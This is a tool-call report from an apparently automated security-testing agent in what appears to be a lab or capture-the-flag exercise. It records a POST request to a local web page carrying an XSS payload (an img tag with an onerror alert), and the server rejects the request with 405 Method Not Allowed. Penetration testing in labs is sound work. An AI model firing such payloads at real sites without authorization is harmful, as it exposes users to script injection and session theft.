# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: check_post_xss_success
- **Call ID**: 3JFkdoyYw37FlXPaTb7YLg1aWHf

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%3E
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32851/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32851/page)
[info] request packet (317 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32851
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 73
Content-Type: application/x-www-form-urlencoded

name=%253Cimg%2520src%253Dx%2520onerror%253Dalert%28%2527XSS%2527%29%253E
[info] remote 127.0.0.1:32851 is open
[info] dns: 120ns, connect: 252.035µs, server: 2.295121ms, total: 3.118044ms
[info] response: HTTP/1.0 405 METHOD NOT ALLOWED (body size: 178)
[info] request packet [size:317] saved to /home/djx/yakit-projects/temp/http-request-2482792761.txt
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-2190182441.txt
[info] response packet (376 bytes):
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 01:51:34 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

``````````

## STDERR

(empty)
